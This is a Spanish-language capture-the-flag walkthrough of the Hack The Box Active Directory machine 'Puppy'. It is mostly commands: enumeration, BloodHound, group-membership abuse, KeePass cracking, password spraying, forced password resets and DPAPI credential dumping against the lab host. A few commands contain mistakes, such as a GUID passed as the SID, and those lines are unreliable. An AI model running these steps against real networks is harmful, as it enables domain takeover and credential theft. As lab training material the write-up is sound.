---
hidden: true
icon: microsoft
---

# Puppy

{% embed url="https://app.hackthebox.com/machines/puppy" %}

As is common in real life pentests, you will start the Puppy box with credentials for the following account: levi.james / KingofAkron2025!

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

## Reconnaissance

espace de travail&#x20;

```bash
mkdir {nmap,content,script,exploit]

ping -c 1 10.129.232.75
```

<figure><img src="../../.gitbook/assets/image (2951).png" alt=""><figcaption></figcaption></figure>

scan nmap

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.232.75 -oG allPorts
```

> 53,88,111,135,139,389,445,464,593,636,2049,3260,3268,3269,5985,9389,49664,49667,49669,49676,49691,51877,52850

<figure><img src="../../.gitbook/assets/image (2965).png" alt=""><figcaption></figcaption></figure>

scna version

```bash
nmap -sCV -p53,88,111,135,139,389,445,464,593,636,2049,3260,3268,3269,5985,9389,49664,49667,49669,49676,49691,51877,52850 10.129.232.75 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (2966).png" alt=""><figcaption></figcaption></figure>

vamos a poner en el etc hosts

```bash
echo '10.129.232.75 dc.puppy.htb puppy.htb'
```

<figure><img src="../../.gitbook/assets/image (2968).png" alt=""><figcaption></figcaption></figure>

vamos a enumerar users

{% code overflow="wrap" %}
```bash
rpcclient -U 'levi.james%KingofAkron2025!' 10.129.232.75 -c 'enumdomusers' | awk -F'[][]' '/user:/ {print $2}' > users.txt
```
{% endcode %}

> Administrator\
> Guest\
> krbtgt\
> levi.james\
> ant.edwards\
> adam.silver\
> jamie.williams\
> steph.cooper\
> steph.cooper\_adm

<figure><img src="../../.gitbook/assets/image (2969).png" alt=""><figcaption></figcaption></figure>

vamos a lanzar u nbloood houdn&#x20;

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'levi.james' -p 'KingofAkron2025!' -d puppy.htb -dc dc.puppy.htb -ns 10.129.232.75 -c All --zip
```
{% endcode %}

y vemos que unuestro usuario es miembro del grupo hr y este tiene genericwrite al grupo developers&#x20;

<figure><img src="../../.gitbook/assets/image (2970).png" alt=""><figcaption></figcaption></figure>

vamos vamos a añadir al gurpo&#x20;

{% code overflow="wrap" %}
```bash
net rpc group addmem "DEVELOPERS" "LEVI.JAMES" -U "puppy.htb"/"levi.james"%'KingofAkron2025!' -S "10.129.232.75"
```
{% endcode %}

y chekeamos

{% code overflow="wrap" %}
```bash
net rpc group members 'DEVELOPERS' -U "puppy.htb"/"levi.james"%'KingofAkron2025!' -S "10.129.232.75"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2971).png" alt=""><figcaption></figcaption></figure>

y ahora podemos leer de la carpteta  DEV  en smb

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2976).png" alt=""><figcaption></figcaption></figure>

nos conectmoas&#x20;

{% code overflow="wrap" %}
```bash
smbclient --user "levi.james" --password 'KingofAkron2025!' "//10.129.232.75/DEV"
```
{% endcode %}

y hay una carpeta projetc u nfichero keepas y uns instalador keeps xc&#x20;

lo descaramos todo&#x20;

{% code overflow="wrap" %}
```bash
prompt OFF
recurse ON
mget *
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2977).png" alt=""><figcaption></figcaption></figure>

vamos a romper el keepass

{% code overflow="wrap" %}
```
keepass2john recovery.kdbx
```
{% endcode %}

nos genera este hash

{% code overflow="wrap" %}
```bash
recovery:$keepass$*4*37*ef636ddf*67108864*19*4*bf70d9925723ccf623575d62e4c4fb590a2b2b4323ac35892cf2662853527714*d421b15d6c79e29ecb70c8e1c2e92b4b27dc8d9ae6d8107292057feb92441470*03d9a29a67fb4bb500000400021000000031c1f2e6bf714350be5805216afc5aff0304000000010000000420000000bf70d9925723ccf623575d62e4c4fb590a2b2b4323ac35892cf266285352771407100000000ab56ae17c5cebf440092907dac20a350b8b00000000014205000000245555494410000000ef636ddf8c29444b91f7a9a403e30a0c05010000004908000000250000000000000005010000004d080000000000000400000000040100000050040000000400000042010000005320000000d421b15d6c79e29ecb70c8e1c2e92b4b27dc8d9ae6d8107292057feb9244147004010000005604000000130000000000040000000d0a0d0a*31614848015626f2451cc4d07ce9a281a416c8e8c2ff8cc45c69ce1f4daef0e9
```
{% endcode %}

y lo rompemos&#x20;

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

y nos da esta pass:&#x20;

* liverpool

<figure><img src="../../.gitbook/assets/image (2978).png" alt=""><figcaption></figcaption></figure>

y tenemos varios usuarios con sus contraseñas

estas son las pass

> HJKL2025!\
> Antman2025!\
> JamieLove2025!\
> ILY2025!\
> Steve2025!

<figure><img src="../../.gitbook/assets/image (2979).png" alt=""><figcaption></figcaption></figure>

vamos a burte forc rcon todos los usuarios&#x20;

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.75 -u users.txt -p passwords --continue-on-success
```
{% endcode %}

y el usuario ant edwars tiene la password Antman2025!

<figure><img src="../../.gitbook/assets/image (2980).png" alt=""><figcaption></figcaption></figure>

vemos que estamos con este usuario en el gurpo seniro devs y tengo gernic al al ussuario adm silver&#x20;

<figure><img src="../../.gitbook/assets/image (2981).png" alt=""><figcaption></figcaption></figure>

le cmabiamos la contraseña

{% code overflow="wrap" %}
```bash
net rpc password "Adam.silver" "newP@ssword2022" -U "puppy.htb"/"ant.edwards"%'Antman2025!' -S "10.129.232.75"
```
{% endcode %}

y nos conectmoas pero vemos que la cuenta esta disable&#x20;

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.75 -u 'Adam.silver' -p 'newP@ssword2022'   
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2982).png" alt=""><figcaption></figcaption></figure>

vamos a activsr la cuenta

{% code overflow="wrap" %}
```bash
ldap_shell.py -dc-ip 10.129.232.75 'puppy.htb/ant.edwards:Antman2025!'@dc.puppy.htb -debug
```
{% endcode %}

y despeus acivamos

{% code overflow="wrap" %}
```bash
enable_account adam.silver
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2983).png" alt=""><figcaption></figcaption></figure>

y nos podemos conectar con winrm y conseugnos el falg&#x20;

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.232.75 -u 'Adam.silver' -p 'newP@ssword2022'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2984).png" alt=""><figcaption></figcaption></figure>

vemos que en la raiz hay una caprtea backup con un zip los descargmo

{% code overflow="wrap" %}
```bash
download "C:/Backups/site-backup-2024-12-30.zip"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2985).png" alt=""><figcaption></figcaption></figure>

y vemoas que hay un archgivo nms-auth-config.xml.bak con una contraeña&#x20;

{% code overflow="wrap" %}
```bash
ChefSteph2025!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2986).png" alt=""><figcaption></figcaption></figure>

y vemos que este corresponde a steph copper&#x20;

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.75 -u users.txt -p 'ChefSteph2025!' --continue-on-success 
```
{% endcode %}

laznamos un windpeas

y vemos que hay credentials en memoria&#x20;

<figure><img src="../../.gitbook/assets/image (2987).png" alt=""><figcaption></figcaption></figure>

Manual Dumping Dumping Credentials from Windows Vault¶

{% code overflow="wrap" %}
```bash
Get-ChildItem -Hidden C:\Users\<user>\AppData\Roaming\Microsoft\Credentials\

Get-ChildItem -Hidden C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials\
```
{% endcode %}

y vemos esto&#x20;

C8D69EBE9A43E9DEBF6B5FBD48B521B9

<figure><img src="../../.gitbook/assets/image (2988).png" alt=""><figcaption></figcaption></figure>

nos lo descargmoa&#x20;

consegumos el sid&#x20;

{% code overflow="wrap" %}
```bash
cd "C:/Users/steph.cooper/AppData/Roaming/Microsoft/Protect/"
```
{% endcode %}

es este&#x20;

whoami /all

S-1-5-21-1487982659-1829050783-2281216199-1107

556a2412-1275-4ccf-b721-e6a0b4f90407

<figure><img src="../../.gitbook/assets/image (2989).png" alt=""><figcaption></figcaption></figure>

y lo descritp&#x20;

{% code overflow="wrap" %}
```
dpapi.py masterkey -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -sid 556a2412-1275-4ccf-b721-e6a0b4f90407 -password 'ChefSteph2025!'
```
{% endcode %}
